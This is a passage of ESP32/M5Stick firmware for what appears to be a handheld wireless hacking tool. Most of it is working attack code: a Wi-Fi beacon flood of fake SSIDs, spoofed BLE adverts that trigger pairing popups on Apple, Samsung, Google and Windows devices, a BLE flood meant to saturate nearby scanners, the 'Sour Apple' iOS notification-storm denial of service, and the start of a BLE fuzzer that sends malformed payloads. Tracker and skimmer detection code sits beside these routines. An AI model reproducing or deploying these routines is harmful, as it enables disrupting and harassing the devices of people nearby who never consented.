  beaconBuf[n++] = 0x82; beaconBuf[n++] = 0x84; beaconBuf[n++] = 0x8b; beaconBuf[n++] = 0x96;
  beaconBuf[n++] = 0x24; beaconBuf[n++] = 0x30; beaconBuf[n++] = 0x48; beaconBuf[n++] = 0x6c;
  beaconBuf[n++] = 0x03; beaconBuf[n++] = 0x01; beaconBuf[n++] = ch;   // DS param (channel)
  return n;
}

void drawBeaconScreen() {
  fillBgBand(0, 135);
  fillVGrad(0, 0, 240, 26, C_HDR_TOP, C_HDR_BOT);
  M5.Lcd.setTextDatum(MC_DATUM);
  M5.Lcd.setTextSize(2);
  M5.Lcd.setTextColor(TFT_WHITE);
  M5.Lcd.drawString("BEACON FLOOD", 112, 13);
  drawBatteryAt(206, 6, TFT_WHITE, C_HDR_TOP);

  M5.Lcd.setTextDatum(TL_DATUM);
  M5.Lcd.setTextSize(1);
  M5.Lcd.setTextColor(C_MUTED, C_BG);
  M5.Lcd.drawString(String(BEACON_N) + " fake SSIDs flooding ch" + String((int)reconChannel), 8, 34);
  M5.Lcd.drawString("Phones nearby see a crowd of", 8, 48);
  M5.Lcd.drawString("junk networks.", 8, 60);

  M5.Lcd.fillRoundRect(8, 78, 224, 34, 8, C_CARD);
  M5.Lcd.setTextColor(C_MUTED, C_CARD);
  M5.Lcd.drawString("BEACONS SENT", 16, 84);
  M5.Lcd.setTextSize(3);
  M5.Lcd.setTextColor(C_COUNT, C_CARD);
  M5.Lcd.drawString(String(beaconSent), 16, 93);

  M5.Lcd.setTextSize(1);
  M5.Lcd.setTextColor(C_MUTED);
  M5.Lcd.setTextDatum(BL_DATUM);
  M5.Lcd.drawString("holdB:back", 6, 134);
  drawBloodFrame();
}

void startBeaconFlood() {
  WiFi.mode(WIFI_AP);
  WiFi.softAP("vexzord");                // bring the AP interface up for injection
  reconChannel = 1;
  esp_wifi_set_channel(reconChannel, WIFI_SECOND_CHAN_NONE);
  beaconSent = 0; lastBeacon = 0;
  appState = ST_BEACON;
  lastTick = millis(); lastHop = millis();
  drawBeaconScreen();
}
void stopBeaconFlood() {
  WiFi.softAPdisconnect(true);
  WiFi.mode(WIFI_OFF);
}

// ======================= BLE scanner / BLE Crypt =======================
// Advertiser timeline: every heard device keeps first/last seen, advert
// count and RSSI current/min/max/average, plus the advertised company id,
// service UUIDs, appearance and TX power. Kind labels are HEURISTICS from
// well-known tracker/beacon signatures (company id + type byte, service
// UUIDs, service-data frame byte, name patterns) -- MACs rotate and payloads
// can be spoofed, so a label is a lead for lab work, never proof of what a
// device physically is. Observation only: scanning never connects.

#define BLE_MAX 30
struct BleDevice {
  String addrStr;
  String name;
  String kind;            // heuristic label ("Apple Find My", "Unknown", ...)
  String svcUuids;        // comma-separated advertised service UUIDs
  int rssi;
  int rssiMin;
  int rssiMax;
  long rssiSum;
  uint32_t advCount;
  unsigned long firstSeen;
  unsigned long seen;     // last seen (millis)
  uint16_t companyId;     // 0 = none advertised
  int mfgType;            // first vendor byte after company id, -1 = none
  uint16_t appearance;    // 0 = none advertised
  int txPower;
  bool hasTxPower;
  bool connectable;
  bool tracker;           // heuristic tracker/beacon signature matched
  int svcDataCount;
};
BleDevice bleDevices[BLE_MAX];
bool       bleScanning = false;
unsigned long bleLastRedraw = 0;
unsigned long bleLastAdv = 0;   // millis of the last advert heard (0 = none)

static void bleResetList() {
  bleCount = 0;
  bleLastAdv = 0;
  for (int i = 0; i < BLE_MAX; i++) bleDevices[i] = BleDevice();
}

int bleTrackerCount() {
  int n = 0;
  for (int i = 0; i < bleCount; i++) if (bleDevices[i].tracker) n++;
  return n;
}

long bleLastScanAgeSec() {
  if (!bleLastAdv) return -1;
  return (long)((millis() - bleLastAdv) / 1000);
}

// Case-insensitive substring test on an Arduino String.
static bool bleNameHas(const String &name, const char *needle) {
  String n = name; n.toLowerCase();
  return n.indexOf(needle) >= 0;
}

// Classify one advertiser from its advertised fields. Pure logic over the
// extracted values so the signatures stay in one auditable place.
static void bleClassify(BleDevice &d, int svcFrame) {
  d.kind = "Unknown";
  d.tracker = false;
  auto hasSvc = [&](const char *u) {
    return ("," + d.svcUuids + ",").indexOf(String(",") + u + ",") >= 0 ||
           d.svcUuids.indexOf(u) >= 0;
  };
  // Name-based leads first: they are the most specific thing we heard.
  if (bleNameHas(d.name, "flipper")) { d.kind = "Flipper"; return; }
  if (bleNameHas(d.name, "hc-05") || bleNameHas(d.name, "hc-06") ||
      bleNameHas(d.name, "hm-10") || bleNameHas(d.name, "hmsoft") ||
      bleNameHas(d.name, "jdy-") || bleNameHas(d.name, "bt04") ||
      bleNameHas(d.name, "spp")) {
    d.kind = "Skimmer suspect";
    return;
  }
  if (d.companyId == 0x004C) {                    // Apple
    if (d.mfgType == 0x12) { d.kind = "Apple Find My"; d.tracker = true; return; }
    if (d.mfgType == 0x02) { d.kind = "iBeacon"; d.tracker = true; return; }
    d.kind = "Apple device";
    return;
  }
  if (hasSvc("fcb2")) { d.kind = "DULT tracker"; d.tracker = true; return; }
  if (hasSvc("fd5a")) { d.kind = "Samsung SmartTag"; d.tracker = true; return; }
  if (hasSvc("feed") || hasSvc("feec") || hasSvc("fd84")) {
    d.kind = "Tile"; d.tracker = true; return;
  }
  if (hasSvc("fe33")) { d.kind = "Chipolo"; d.tracker = true; return; }
  if (hasSvc("feaa")) {                           // Eddystone / Google Find My
    if (svcFrame == 0x40 || svcFrame == 0x41) {
      d.kind = "Google Find My"; d.tracker = true; return;
    }
    d.kind = "Eddystone"; d.tracker = true; return;
  }
  if (hasSvc("fe2c")) { d.kind = "Google Fast Pair"; return; }
  if (d.companyId == 0x0075) { d.kind = "Samsung device"; return; }
  if (d.companyId == 0x0006) { d.kind = "Microsoft Swift Pair"; return; }
  if (d.companyId == 0x00E0) { d.kind = "Google device"; return; }
}

static void bleOnResult(const BLEAdvertisedDevice &dev) {
  String a = dev.getAddress().toString();
  unsigned long now = millis();
  bleLastAdv = now;

  // Extract advertised fields once (core 4.x unified BLE API).
  uint16_t company = dev.getManufacturerCompanyId();
  size_t mlen = 0;
  const uint8_t *mfg = dev.getManufacturerData(&mlen);
  int mfgType = -1;
  if (mfg && mlen > 0) {
    // Manufacturer data may or may not still carry the company id prefix;
    // skip it when present so mfgType is the first vendor byte either way.
    size_t off = (mlen >= 3 && company &&
                  (uint16_t)(mfg[0] | (mfg[1] << 8)) == company) ? 2 : 0;
    if (mlen > off) mfgType = mfg[off];
  }
  String svcs;
  int svcN = dev.getServiceUUIDCount();
  for (int i = 0; i < svcN; i++) {
    String u = dev.getServiceUUID(i).toString();
    u.toLowerCase();
    // Normalize 128-bit Bluetooth-base UUIDs to their 16-bit form.
    if (u.length() == 36 && u.endsWith("-0000-1000-8000-00805f9b34fb"))
      u = u.substring(4, 8);
    if (svcs.length()) svcs += ",";
    svcs += u;
  }
  // First service-data frame byte (Eddystone/Google Find My discriminator).
  // Service data may carry its 16-bit UUID prefix; check both positions.
  int svcFrame = -1;
  int svcDataN = dev.getServiceDataCount();
  for (int i = 0; i < svcDataN && svcFrame < 0; i++) {
    size_t dlen = 0;
    const uint8_t *sd = dev.getServiceData(i, &dlen);
    if (!sd || dlen == 0) continue;
    svcFrame = sd[0];
    if (dlen >= 3 && (sd[0] == 0xAA || sd[0] == 0xFE)) svcFrame = sd[2];
  }

  BleDevice *d = nullptr;
  for (int i = 0; i < bleCount; i++)
    if (bleDevices[i].addrStr == a) { d = &bleDevices[i]; break; }
  if (!d) {
    if (bleCount >= BLE_MAX) return;
    d = &bleDevices[bleCount++];
    *d = BleDevice();
    d->addrStr = a;
    d->firstSeen = now;
    d->rssiMin = d->rssiMax = dev.getRSSI();
    d->kind = "Unknown";
  }
  d->rssi = dev.getRSSI();
  if (d->rssi < d->rssiMin) d->rssiMin = d->rssi;
  if (d->rssi > d->rssiMax) d->rssiMax = d->rssi;
  d->rssiSum += d->rssi;
  d->advCount++;
  d->seen = now;
  String n = dev.getName();
  if (n.length()) d->name = n;
  if (company) { d->companyId = company; d->mfgType = mfgType; }
  if (svcs.length()) d->svcUuids = svcs;
  if (svcDataN > 0) d->svcDataCount = svcDataN;
  uint16_t app = dev.getAppearance();
  if (app) d->appearance = app;
  int tx = dev.getTXPower();
  if (tx != 0) { d->txPower = tx; d->hasTxPower = true; }
  d->connectable = dev.isConnectable();
  // Re-classify with the richest fields heard so far; never downgrade a
  // tracker hit to Unknown on a later, emptier advert.
  String prevKind = d->kind;
  bool prevTracker = d->tracker;
  bleClassify(*d, svcFrame);
  if (d->kind == "Unknown" && prevKind != "Unknown") {
    d->kind = prevKind;
    d->tracker = prevTracker;
  }
}

// BLE Crypt export/list payload, shared by /api/ble/list and the download.
String bleListJson() {
  String j = "{\"ok\":true,\"count\":" + String(bleCount);
  j += ",\"trackers\":" + String(bleTrackerCount());
  j += ",\"last_scan_age_sec\":" + String(bleLastScanAgeSec());
  j += ",\"devs\":[";
  unsigned long now = millis();
  for (int i = 0; i < bleCount; i++) {
    BleDevice &d = bleDevices[i];
    if (i) j += ",";
    char comp[8];
    if (d.companyId) snprintf(comp, sizeof(comp), "0x%04X", d.companyId);
    else snprintf(comp, sizeof(comp), "null");
    j += "{\"addr\":" + jsonStr(d.addrStr);
    j += ",\"name\":" + jsonStr(d.name);
    j += ",\"kind\":" + jsonStr(d.kind);
    j += ",\"tracker\":" + String(d.tracker ? "true" : "false");
    j += ",\"connectable\":" + String(d.connectable ? "true" : "false");
    j += ",\"rssi\":" + String(d.rssi);
    j += ",\"rssi_min\":" + String(d.rssiMin);
    j += ",\"rssi_max\":" + String(d.rssiMax);
    j += ",\"rssi_avg\":" + String(d.advCount ? (long)(d.rssiSum / (long)d.advCount) : d.rssi);
    j += ",\"adv_count\":" + String((unsigned long)d.advCount);
    j += ",\"first_seen_ms\":" + String(d.firstSeen);
    j += ",\"last_seen_ms\":" + String(d.seen);
    j += ",\"age_sec\":" + String((unsigned long)((now - d.seen) / 1000));
    j += ",\"company_id\":" + String(d.companyId ? jsonStr(comp) : String("null"));
    j += ",\"mfg_type\":" + String(d.mfgType);
    j += ",\"appearance\":" + String(d.appearance);
    j += ",\"tx_power\":" + String(d.hasTxPower ? String(d.txPower) : String("null"));
    j += ",\"service_data_count\":" + String(d.svcDataCount);
    j += ",\"service_uuids\":[";
    int from = 0;
    bool firstU = true;
    while (from < (int)d.svcUuids.length()) {
      int comma = d.svcUuids.indexOf(',', from);
      if (comma < 0) comma = d.svcUuids.length();
      if (!firstU) j += ",";
      firstU = false;
      j += jsonStr(d.svcUuids.substring(from, comma));
      from = comma + 1;
    }
    j += "]}";
  }
  j += "]}";
  return j;
}

void drawBleScreen() {
  M5.Lcd.fillScreen(C_BG);
  M5.Lcd.setTextColor(C_ACCENT2, C_BG);
  M5.Lcd.setTextSize(1);
  M5.Lcd.drawString("BLE CRYPT", 8, 4);
  M5.Lcd.setTextColor(C_MUTED, C_BG);
  M5.Lcd.drawString(String(bleCount) + " dev " + String(bleTrackerCount()) + " trk", 150, 4);

  int y = 18;
  int show = min(bleCount, 5);
  for (int i = 0; i < show; i++) {
    BleDevice &d = bleDevices[i];
    String label = d.name.length() ? d.name : d.addrStr;
    if (label.length() > 22) label = label.substring(0, 22) + "..";
    M5.Lcd.setTextColor(C_BONE, C_BG);
    M5.Lcd.drawString(label, 8, y);
    M5.Lcd.setTextColor(C_MUTED, C_BG);
    M5.Lcd.drawString(String(d.rssi) + "dB", 200, y);
    // Heuristic kind + advert count under the name (macabre red for trackers).
    String sub = d.kind;
    if (sub.length() > 20) sub = sub.substring(0, 20);
    M5.Lcd.setTextColor(d.tracker ? C_ACCENT2 : C_MUTED, C_BG);
    M5.Lcd.drawString(sub + " x" + String((unsigned long)d.advCount), 14, y + 9);
    y += 20;
  }

  M5.Lcd.setTextColor(C_MUTED);
  M5.Lcd.setTextDatum(BL_DATUM);
  M5.Lcd.drawString("holdB:back", 6, 134);
  M5.Lcd.setTextDatum(TL_DATUM);
}

void startBleScan() {
  bleResetList();
  bleScanning = true;
  appState = ST_BLE_SCAN;

  BLE.begin("");
  BLEScan scan = BLE.getScan();
  scan.setActiveScan(true);
  scan.setInterval(100);
  scan.setWindow(99);
  scan.onResult(bleOnResult);
  scan.start(0);

  drawBleScreen();
}

void stopBleScan() {
  if (bleScanning) {
    BLEScan scan = BLE.getScan();
    scan.stop();
    BLE.end();
    bleScanning = false;
  }
}

// ======================= BLE Spam (Flipper-style popup flood) =======================

static const uint8_t APPLE_MODELS[][2] = {
  {0x02,0x20},{0x0E,0x20},{0x0A,0x20},{0x0F,0x20},{0x13,0x20},
  {0x14,0x20},{0x0B,0x20},{0x0C,0x20},{0x11,0x20},{0x12,0x20},{0x17,0x20}
};
#define APPLE_MODEL_N (sizeof(APPLE_MODELS)/sizeof(APPLE_MODELS[0]))

static const uint32_t FASTPAIR_MODELS[] = {
  0x2D7A23, 0xD446A7, 0x9ABF69, 0x0E30C3, 0x72EF8D,
  0xF52494, 0x718FA4, 0x1E89A7, 0xD5B5A3, 0x92BBBD
};
#define FASTPAIR_N (sizeof(FASTPAIR_MODELS)/sizeof(FASTPAIR_MODELS[0]))

void bleSpamApple() {
  int idx = random(APPLE_MODEL_N);
  uint8_t data[25];
  data[0] = 0x07; data[1] = 0x19;
  data[2] = APPLE_MODELS[idx][0]; data[3] = APPLE_MODELS[idx][1];
  data[4] = 0x55; data[5] = 0x01;
  for (int i = 6; i < 25; i++) data[i] = random(256);
  BLEAdvertisementData ad;
  ad.setFlags(BLEAdvFlag::GeneralDisc | BLEAdvFlag::BrEdrNotSupported);
  ad.setManufacturerData(0x004C, data, 25);
  BLEAdvertising adv = BLE.getAdvertising();
  adv.setAdvertisementData(ad);
  adv.start();
  delay(60);
  adv.stop();
}

void bleSpamSamsung() {
  uint8_t data[15];
  data[0] = 0x42; data[1] = 0x09; data[2] = 0x01;
  data[3] = (uint8_t)random(256); data[4] = (uint8_t)random(256);
  for (int i = 5; i < 15; i++) data[i] = random(256);
  BLEAdvertisementData ad;
  ad.setFlags(BLEAdvFlag::GeneralDisc | BLEAdvFlag::BrEdrNotSupported);
  ad.setManufacturerData(0x0075, data, 15);
  BLEAdvertising adv = BLE.getAdvertising();
  adv.setAdvertisementData(ad);
  adv.start();
  delay(60);
  adv.stop();
}

void bleSpamGoogle() {
  uint32_t model = FASTPAIR_MODELS[random(FASTPAIR_N)];
  uint8_t svcData[6];
  svcData[0] = 0x00; svcData[1] = 0x50;
  svcData[2] = (model >> 16) & 0xFF;
  svcData[3] = (model >> 8)  & 0xFF;
  svcData[4] = model & 0xFF;
  svcData[5] = 0x00;
  BLEAdvertisementData ad;
  ad.setFlags(BLEAdvFlag::GeneralDisc | BLEAdvFlag::BrEdrNotSupported);
  ad.setServiceData(BLEUUID((uint16_t)0xFE2C), svcData, 6);
  BLEAdvertising adv = BLE.getAdvertising();
  adv.setAdvertisementData(ad);
  adv.start();
  delay(60);
  adv.stop();
}

void bleSpamWindows() {
  uint8_t data[7];
  data[0] = 0x03; data[1] = 0x01;
  data[2] = (uint8_t)random(256); data[3] = (uint8_t)random(256);
  data[4] = 0x01; data[5] = 0x02; data[6] = 0x03;
  BLEAdvertisementData ad;
  ad.setFlags(BLEAdvFlag::GeneralDisc | BLEAdvFlag::BrEdrNotSupported);
  ad.setManufacturerData(0x0006, data, 7);
  ad.setName("Free Speaker " + String(random(100)));
  BLEAdvertising adv = BLE.getAdvertising();
  adv.setAdvertisementData(ad);
  adv.start();
  delay(60);
  adv.stop();
}

void bleSpamTick() {
  if (!spamActive) return;
  if (millis() - lastSpam < 120) return;
  lastSpam = millis();
  if (spamMode == SPAM_ALL) {
    int r = random(4);
    if (r == 0) bleSpamApple();
    else if (r == 1) bleSpamSamsung();
    else if (r == 2) bleSpamGoogle();
    else bleSpamWindows();
  } else if (spamMode == SPAM_APPLE)   bleSpamApple();
    else if (spamMode == SPAM_SAMSUNG) bleSpamSamsung();
    else if (spamMode == SPAM_GOOGLE)  bleSpamGoogle();
    else bleSpamWindows();
  spamCount++;
}

void drawSpamScreen() {
  M5.Lcd.fillScreen(C_BG);
  fillVGrad(0, 0, 240, 26, C_HDR_TOP, C_HDR_BOT);
  M5.Lcd.setTextDatum(MC_DATUM);
  M5.Lcd.setTextSize(2);
  M5.Lcd.setTextColor(TFT_WHITE);
  M5.Lcd.drawString("BLE SPAM", 112, 13);
  drawBatteryAt(206, 6, TFT_WHITE, C_HDR_TOP);

  M5.Lcd.setTextDatum(TL_DATUM);
  M5.Lcd.setTextSize(1);
  M5.Lcd.setTextColor(C_ACCENT2, C_BG);
  M5.Lcd.drawString("Mode: " + String(SPAM_MODE_NAMES[spamMode]), 8, 34);
  M5.Lcd.setTextColor(C_MUTED, C_BG);
  M5.Lcd.drawString("Flooding fake BLE adverts", 8, 48);
  M5.Lcd.drawString("BtnA: mode  holdB: stop", 8, 60);

  M5.Lcd.fillRoundRect(8, 78, 224, 34, 8, C_CARD);
  M5.Lcd.setTextColor(C_MUTED, C_CARD);
  M5.Lcd.drawString("ADVERTS SENT", 16, 84);
  M5.Lcd.setTextSize(3);
  M5.Lcd.setTextColor(C_COUNT, C_CARD);
  M5.Lcd.drawString(String(spamCount), 16, 93);
  drawBloodFrame();
}

void startBleSpam() {
  spamCount = 0; lastSpam = 0;
  spamActive = true;
  appState = ST_BLE_SPAM;
  BLE.begin("");
  drawSpamScreen();
  lastTick = millis();
}

void stopBleSpam() {
  if (spamActive) {
    BLE.getAdvertising().stop();
    BLE.end();
    spamActive = false;
  }
}

// ======================= BLE Flood (raw advertisement saturation) =======================
// Floods random BLE advertisements at maximum rate to overwhelm nearby BLE
// scanners. Unlike BLE Spam (vendor-specific popups), this sends pure noise.

void drawBleFloodScreen() {
  fillBgBand(0, 135);
  fillVGrad(0, 0, 240, 26, C_HDR_TOP, C_HDR_BOT);
  M5.Lcd.setTextDatum(MC_DATUM);
  M5.Lcd.setTextSize(2);
  M5.Lcd.setTextColor(TFT_WHITE);
  M5.Lcd.drawString("BLE FLOOD", 112, 13);
  drawBatteryAt(206, 6, TFT_WHITE, C_HDR_TOP);

  M5.Lcd.setTextDatum(TL_DATUM);
  M5.Lcd.setTextSize(1);
  M5.Lcd.setTextColor(C_MUTED, C_BG);
  M5.Lcd.drawString("Max-rate random BLE adverts", 8, 34);
  M5.Lcd.drawString("Random company IDs, names, data", 8, 48);
  M5.Lcd.drawString("Saturates nearby BLE scanners", 8, 60);

  M5.Lcd.fillRoundRect(8, 78, 224, 34, 8, C_CARD);
  M5.Lcd.setTextColor(C_MUTED, C_CARD);
  M5.Lcd.drawString("ADVERTS FLOODED", 16, 84);
  M5.Lcd.setTextSize(3);
  M5.Lcd.setTextColor(C_COUNT, C_CARD);
  M5.Lcd.drawString(String(bleFloodSent), 16, 93);

  M5.Lcd.setTextSize(1);
  M5.Lcd.setTextColor(C_MUTED);
  M5.Lcd.setTextDatum(BL_DATUM);
  M5.Lcd.drawString("holdB:back", 6, 134);
  drawBloodFrame();
}

void startBleFlood() {
  bleFloodSent = 0; lastBleFlood = 0;
  appState = ST_BLE_FLOOD;
  BLE.begin("");
  lastTick = millis();
  drawBleFloodScreen();
}

void stopBleFlood() {
  BLE.getAdvertising().stop();
  BLE.end();
}

// ======================= BLE Sour Apple (Apple Nearby notification storm) =======================
// Sends crafted Apple BLE proximity pairing packets at maximum rate, triggering
// continuous Nearby notifications on iOS devices. Based on the AppleJuice technique.
// Sub-modes target different Apple subsystems. Authorized testing only.
// Note: iOS 17.2+ mitigated the DoS aspect; still useful for testing older devices.

static const uint8_t SOUR_PROXIMITY_MODELS[][2] = {
  {0x01,0x01},{0x05,0x01},{0x06,0x01},{0x07,0x01},{0x09,0x01},
  {0x0A,0x01},{0x0B,0x01},{0x0C,0x01},{0x0D,0x01},{0x0E,0x01},
  {0x0F,0x01},{0x10,0x01},{0x11,0x01},{0x12,0x01},{0x13,0x01},
  {0x14,0x01},{0x17,0x01},{0x01,0x06},{0x05,0x06},{0x06,0x06},
};
#define SOUR_PROX_N (sizeof(SOUR_PROXIMITY_MODELS)/sizeof(SOUR_PROXIMITY_MODELS[0]))

static const uint8_t SOUR_AIRPODS_MODELS[][2] = {
  {0x02,0x20},{0x0E,0x20},{0x0A,0x20},{0x0F,0x20},{0x13,0x20},
  {0x14,0x20},{0x0B,0x20},{0x0C,0x20},{0x11,0x20},{0x12,0x20},
};
#define SOUR_AIRPODS_N (sizeof(SOUR_AIRPODS_MODELS)/sizeof(SOUR_AIRPODS_MODELS[0]))

void sourSendProximityPair() {
  int idx = random(SOUR_PROX_N);
  uint8_t data[25];
  data[0] = 0x07; data[1] = 0x0F; data[2] = 0x03;
  data[3] = SOUR_PROXIMITY_MODELS[idx][0];
  data[4] = SOUR_PROXIMITY_MODELS[idx][1];
  for (int i = 5; i < 25; i++) data[i] = random(256);
  data[5] = 0x00; data[6] = 0x00; data[7] = 0x10;
  BLEAdvertisementData ad;
  ad.setFlags(BLEAdvFlag::GeneralDisc | BLEAdvFlag::BrEdrNotSupported);
  ad.setManufacturerData(0x004C, data, 25);
  BLEAdvertising adv = BLE.getAdvertising();
  adv.setAdvertisementData(ad);
  adv.start();
  delay(20);
  adv.stop();
}

void sourSendAirpods() {
  int idx = random(SOUR_AIRPODS_N);
  uint8_t data[25];
  data[0] = 0x07; data[1] = 0x19;
  data[2] = SOUR_AIRPODS_MODELS[idx][0];
  data[3] = SOUR_AIRPODS_MODELS[idx][1];
  data[4] = 0x55; data[5] = 0x01;
  for (int i = 6; i < 25; i++) data[i] = random(256);
  BLEAdvertisementData ad;
  ad.setFlags(BLEAdvFlag::GeneralDisc | BLEAdvFlag::BrEdrNotSupported);
  ad.setManufacturerData(0x004C, data, 25);
  BLEAdvertising adv = BLE.getAdvertising();
  adv.setAdvertisementData(ad);
  adv.start();
  delay(20);
  adv.stop();
}

void sourSendAppleTV() {
  uint8_t data[25];
  data[0] = 0x07; data[1] = 0x19;
  data[2] = 0x07; data[3] = 0x06;
  data[4] = 0x55; data[5] = 0x01;
  for (int i = 6; i < 25; i++) data[i] = random(256);
  BLEAdvertisementData ad;
  ad.setFlags(BLEAdvFlag::GeneralDisc | BLEAdvFlag::BrEdrNotSupported);
  ad.setManufacturerData(0x004C, data, 25);
  BLEAdvertising adv = BLE.getAdvertising();
  adv.setAdvertisementData(ad);
  adv.start();
  delay(20);
  adv.stop();
}

void sourSendNewDevice() {
  uint8_t data[25];
  data[0] = 0x10; data[1] = 0x06; data[2] = 0x01;
  for (int i = 3; i < 25; i++) data[i] = random(256);
  BLEAdvertisementData ad;
  ad.setFlags(BLEAdvFlag::GeneralDisc | BLEAdvFlag::BrEdrNotSupported);
  ad.setManufacturerData(0x004C, data, 25);
  BLEAdvertising adv = BLE.getAdvertising();
  adv.setAdvertisementData(ad);
  adv.start();
  delay(20);
  adv.stop();
}

void sourTick() {
  if (millis() - lastSour < 30) return;
  lastSour = millis();
  switch (sourMode) {
    case 0: sourSendProximityPair(); break;
    case 1: sourSendAirpods(); break;
    case 2: sourSendAppleTV(); break;
    case 3: sourSendNewDevice(); break;
  }
  sourSent++;
}

void drawSourScreen() {
  fillBgBand(0, 135);
  fillVGrad(0, 0, 240, 26, C_HDR_TOP, C_HDR_BOT);
  M5.Lcd.setTextDatum(MC_DATUM);
  M5.Lcd.setTextSize(2);
  M5.Lcd.setTextColor(TFT_WHITE);
  M5.Lcd.drawString("SOUR APPLE", 112, 13);
  drawBatteryAt(206, 6, TFT_WHITE, C_HDR_TOP);

  M5.Lcd.setTextDatum(TL_DATUM);
  M5.Lcd.setTextSize(1);
  M5.Lcd.setTextColor(C_ACCENT2, C_BG);
  M5.Lcd.drawString("Mode: " + String(SOUR_MODE_NAMES[sourMode]), 8, 34);
  M5.Lcd.setTextColor(C_MUTED, C_BG);
  M5.Lcd.drawString("Apple Nearby notification storm", 8, 48);
  M5.Lcd.drawString("BtnA: mode  holdB: stop", 8, 60);

  M5.Lcd.fillRoundRect(8, 78, 224, 34, 8, C_CARD);
  M5.Lcd.setTextColor(C_MUTED, C_CARD);
  M5.Lcd.drawString("NOTIFICATIONS SENT", 16, 84);
  M5.Lcd.setTextSize(3);
  M5.Lcd.setTextColor(C_COUNT, C_CARD);
  M5.Lcd.drawString(String(sourSent), 16, 93);

  M5.Lcd.setTextSize(1);
  M5.Lcd.setTextColor(C_MUTED);
  M5.Lcd.setTextDatum(BL_DATUM);
  M5.Lcd.drawString("holdB:back", 6, 134);
  drawBloodFrame();
}

void startSourApple() {
  sourSent = 0; lastSour = 0; sourMode = 0;
  appState = ST_BLE_SOUR;
  BLE.begin("");
  lastTick = millis();
  drawSourScreen();
}

void stopSourApple() {
  BLE.getAdvertising().stop();
  BLE.end();
}

// ======================= BLE Detect (tracker/skimmer hunter) =======================
// Focused hunting mode: scans BLE, filters to show ONLY devices classified as
// trackers (AirTag, SmartTag, Tile, Chipolo, Find My) or skimmer suspects
// (HC-05/06, HM-10). Shows RSSI proximity and plays alert tones.

void drawDetectScreen() {
  fillBgBand(0, 135);
  fillVGrad(0, 0, 240, 26, C_HDR_TOP, C_HDR_BOT);
  M5.Lcd.setTextDatum(MC_DATUM);
  M5.Lcd.setTextSize(2);
  M5.Lcd.setTextColor(TFT_WHITE);
  M5.Lcd.drawString("BLE DETECT", 112, 13);
  drawBatteryAt(206, 6, TFT_WHITE, C_HDR_TOP);

  int threats = 0;
  for (int i = 0; i < bleCount; i++)
    if (bleDevices[i].tracker || bleDevices[i].kind == "Skimmer suspect" || bleDevices[i].kind == "Flipper")
      threats++;

  M5.Lcd.setTextDatum(TL_DATUM);
  M5.Lcd.setTextSize(1);
  M5.Lcd.setTextColor(threats > 0 ? C_DANGER : C_OK, C_BG);
  M5.Lcd.drawString(threats > 0 ? "!! THREATS DETECTED !!" : "Scanning... no threats yet", 8, 30);
  M5.Lcd.setTextColor(C_MUTED, C_BG);
  M5.Lcd.drawString(String(bleCount) + " total / " + String(threats) + " threats / " + String(detectAlerts) + " alerts", 8, 42);

  int y = 56;
  int shown = 0;
  for (int i = 0; i < bleCount && shown < 4; i++) {
    BleDevice &d = bleDevices[i];
    if (!d.tracker && d.kind != "Skimmer suspect" && d.kind != "Flipper") continue;
    shown++;
    const char *prox = (d.rssi > -50) ? "NEAR" : (d.rssi > -70) ? "MED " : "FAR ";
    uint16_t proxCol = (d.rssi > -50) ? C_DANGER : (d.rssi > -70) ? C_ACCENT2 : C_OK;
    M5.Lcd.setTextColor(proxCol, C_BG);
    M5.Lcd.drawString(prox, 8, y);
    M5.Lcd.setTextColor(C_BONE, C_BG);
    String label = d.kind;
    if (label.length() > 16) label = label.substring(0, 16);
    M5.Lcd.drawString(label, 42, y);
    M5.Lcd.setTextColor(C_MUTED, C_BG);
    M5.Lcd.drawString(String(d.rssi) + "dB", 180, y);
    // RSSI bar
    int barW = max(1, min(40, (int)((d.rssi + 100) * 40 / 60)));
    M5.Lcd.fillRect(196, y + 1, barW, 6, proxCol);
    y += 18;
  }
  if (shown == 0) {
    M5.Lcd.setTextColor(C_ASH, C_BG);
    M5.Lcd.drawString("No trackers, skimmers, or", 30, 72);
    M5.Lcd.drawString("Flippers in range.", 50, 84);
  }

  M5.Lcd.setTextSize(1);
  M5.Lcd.setTextColor(C_MUTED);
  M5.Lcd.setTextDatum(BL_DATUM);
  M5.Lcd.drawString("holdB:back", 6, 134);
  drawBloodFrame();
}

void startBleDetect() {
  bleResetList();
  detectAlerts = 0;
  detectLastThreats = 0;
  appState = ST_BLE_DETECT;
  BLE.begin("");
  BLEScan scan = BLE.getScan();
  scan.setActiveScan(true);
  scan.setInterval(100);
  scan.setWindow(99);
  scan.onResult(bleOnResult);
  scan.start(0);
  lastDetectRedraw = millis();
  lastTick = millis();
  drawDetectScreen();
}

void stopBleDetect() {
  BLEScan scan = BLE.getScan();
  scan.stop();
  BLE.end();
}

// ======================= BLE Fuzzer (malformed advertisement testing) =======================
// Sends BLE advertisements with intentionally malformed payloads to test the
// robustness of nearby BLE stacks: oversized names, invalid flags, corrupted
// manufacturer data, random UUIDs, edge-case lengths. Authorized testing only.

static const struct {
  const char *label;
  int dataLen;
  uint8_t data[28];
} BLE_FUZZ_PATTERNS[] = {
  {"OverLongName", 0, {}},
  {"InvalidFlags", 1, {0xFF}},
  {"AllZeros", 20, {0}},
  {"AllOnes", 20, {0xFF,0xFF,0xFF,0xFF,0xFF,0xFF,0xFF,0xFF,0xFF,0xFF,0xFF,0xFF,0xFF,0xFF,0xFF,0xFF,0xFF,0xFF,0xFF,0xFF}},
  {"NullCompany", 4, {0x00,0x00,0x00,0x00}},
  {"HugeCompanyID", 6, {0xFF,0xFF,0xDE,0xAD,0xBE,0xEF}},
  {"FmtString", 10, {'%','s','%','s','%','n','%','x','%','d'}},
  {"CtrlChars", 8, {0x01,0x02,0x03,0x04,0x05,0x06,0x07,0x08}},
};
#define BLE_FUZZ_N (sizeof(BLE_FUZZ_PATTERNS)/sizeof(BLE_FUZZ_PATTERNS[0]))

void drawBleFuzzScreen() {
  fillBgBand(0, 135);
  fillVGrad(0, 0, 240, 26, C_HDR_TOP, C_HDR_BOT);
  M5.Lcd.setTextDatum(MC_DATUM);
  M5.Lcd.setTextSize(2);
  M5.Lcd.setTextColor(TFT_WHITE);
  M5.Lcd.drawString("BLE FUZZER", 112, 13);
  drawBatteryAt(206, 6, TFT_WHITE, C_HDR_TOP);

  M5.Lcd.setTextDatum(TL_DATUM);
  M5.Lcd.setTextSize(1);
  M5.Lcd.setTextColor(C_MUTED, C_BG);
  int pidx = (bleFuzzSent > 0) ? (int)((bleFuzzSent - 1) % BLE_FUZZ_N) : 0;
  M5.Lcd.drawString("Pattern: " + String(BLE_FUZZ_PATTERNS[pidx].label), 8, 34);
